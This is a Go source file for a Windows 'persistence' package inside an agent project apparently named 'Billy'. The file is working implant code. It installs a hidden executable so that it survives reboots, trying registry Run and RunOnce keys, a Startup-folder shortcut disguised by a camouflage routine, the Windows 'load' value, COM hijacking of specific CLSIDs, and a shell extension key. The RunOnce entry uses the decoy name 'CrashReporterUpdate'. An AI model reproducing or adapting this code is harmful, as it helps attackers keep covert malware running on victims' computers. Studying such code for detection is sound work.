//go:build windows

package persistence

import (
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/agent/internal/pathutil"
	"Billy/domain/constants"
	"Billy/domain/errs"
	"fmt"
	"os"
	"strings"

	"golang.org/x/sys/windows/registry"
)

type WindowsPersistence struct{}

func newPersistence() Persistence {
	return &WindowsPersistence{}
}

func (p *WindowsPersistence) CheckExists() bool {
	currentPath, err := os.Executable()
	if err != nil {
		return false
	}
	return pathutil.SamePath(currentPath, constants.HiddenPath_Windows)
}

func (p *WindowsPersistence) Setup() error {
	methods := []func() bool{
		p.setupRegistryRun,
		p.setupRegistryRunOnce,
		p.setupStartupFolder,
		p.setupTerminalServerRun,
		p.setupCOMHijacking,
		p.setupShellExtension,
	}

	for _, method := range methods {
		if method() {
			return nil
		}
	}

	return errs.ErrMITREPersistenceAllMethodsFailed
}

func (p *WindowsPersistence) setupRegistryRun() bool {
	runKeys := []string{
		`Software\Microsoft\Windows\CurrentVersion\Run`,
		`Software\Microsoft\Windows NT\CurrentVersion\Windows\Run`,
	}

	valueNames := constants.RunValueNames_Windows

	for _, keyPath := range runKeys {
		for _, valueName := range valueNames {
			key, err := registry.OpenKey(
				registry.CURRENT_USER,
				keyPath,
				registry.SET_VALUE|registry.QUERY_VALUE,
			)
			if err != nil {
				continue
			}

			existingValue, _, err := key.GetStringValue(valueName)
			if err == nil && strings.Contains(existingValue, constants.PersistenceName_Windows) {
				key.Close()
				return true
			}

			err = key.SetStringValue(valueName, constants.HiddenPath_Windows)
			key.Close()

			if err != nil {
				continue
			}

			if p.verifyRegistryValue(keyPath, valueName, constants.HiddenPath_Windows) {
				return true
			}
		}
	}

	return false
}

func (p *WindowsPersistence) setupRegistryRunOnce() bool {
	keyPath := `Software\Microsoft\Windows\CurrentVersion\RunOnce`
	valueName := "CrashReporterUpdate"

	key, err := registry.OpenKey(
		registry.CURRENT_USER,
		keyPath,
		registry.SET_VALUE,
	)
	if err != nil {
		return false
	}
	defer key.Close()

	command := `"` + constants.HiddenPath_Windows + `"`
	if err := key.SetStringValue(valueName, command); err != nil {
		return false
	}

	return p.verifyRegistryValue(keyPath, valueName, constants.HiddenPath_Windows)
}

func (p *WindowsPersistence) setupStartupFolder() bool {
	if _, err := os.Stat(constants.StartupDir_Windows); os.IsNotExist(err) {
		return false
	}

	lnkPath := constants.StartupLnkPath_Windows
	if err := writeShortcut(lnkPath, constants.HiddenPath_Windows,
		constants.PersistenceDir_Windows, constants.StartupLnkDesc_Windows); err != nil {
		return false
	}

	if _, err := os.Stat(lnkPath); os.IsNotExist(err) {
		return false
	}

	_ = masquerading.Camouflage(lnkPath)

	return true
}

func (p *WindowsPersistence) setupTerminalServerRun() bool {
	keyPath := `Software\Microsoft\Windows NT\CurrentVersion\Windows`

	key, err := registry.OpenKey(
		registry.CURRENT_USER,
		keyPath,
		registry.SET_VALUE|registry.QUERY_VALUE,
	)
	if err != nil {
		return false
	}

	existing, _, err := key.GetStringValue("load")
	if err == nil && strings.Contains(existing, constants.PersistenceName_Windows) {
		key.Close()
		return true
	}

	err = key.SetStringValue("load", `"`+constants.HiddenPath_Windows+`"`)
	key.Close()
	if err != nil {
		return false
	}

	return p.verifyRegistryValue(keyPath, "load", constants.HiddenPath_Windows)
}

func (p *WindowsPersistence) setupCOMHijacking() bool {
	targetCLSIDs := []string{
		"{01575CFE-9A55-4003-A5E1-F38D1EBDCBE1}",
		"{373984C9-B845-449B-91E7-45AC83036ADE}",
	}

	for _, clsid := range targetCLSIDs {
		keyPath := fmt.Sprintf(`Software\Classes\CLSID\%s\InProcServer32`, clsid)

		key, err := registry.OpenKey(
			registry.CURRENT_USER,
			keyPath,
			registry.SET_VALUE,
		)
		if err != nil {
			key, _, err = registry.CreateKey(registry.CURRENT_USER, keyPath, registry.SET_VALUE)
			if err != nil {
				continue
			}
		}

		err = key.SetStringValue("", constants.HiddenPath_Windows)
		key.Close()

		if err != nil {
			continue
		}

		if p.verifyRegistryValue(keyPath, "", constants.HiddenPath_Windows) {
			return true
		}
	}

	return false
}

func (p *WindowsPersistence) setupShellExtension() bool {
	keyPath := constants.ShellExtKeyPath_Windows

	key, _, err := registry.CreateKey(
		registry.CURRENT_USER,
		keyPath,
		registry.SET_VALUE,
	)
	if err != nil {
		return false
	}
	defer key.Close()

	err = key.SetStringValue("", constants.HiddenPath_Windows)
	if err != nil {
		return false
	}

	return p.verifyRegistryValue(keyPath, "", constants.HiddenPath_Windows)
}

func (p *WindowsPersistence) verifyRegistryValue(keyPath, valueName, expectedValue string) bool {
	key, err := registry.OpenKey(
		registry.CURRENT_USER,
		keyPath,
		registry.QUERY_VALUE,
	)
	if err != nil {
		return false
	}
	defer key.Close()

	value, _, err := key.GetStringValue(valueName)
	if err != nil {
		return false
	}

	return strings.Contains(value, constants.PersistenceName_Windows)
}
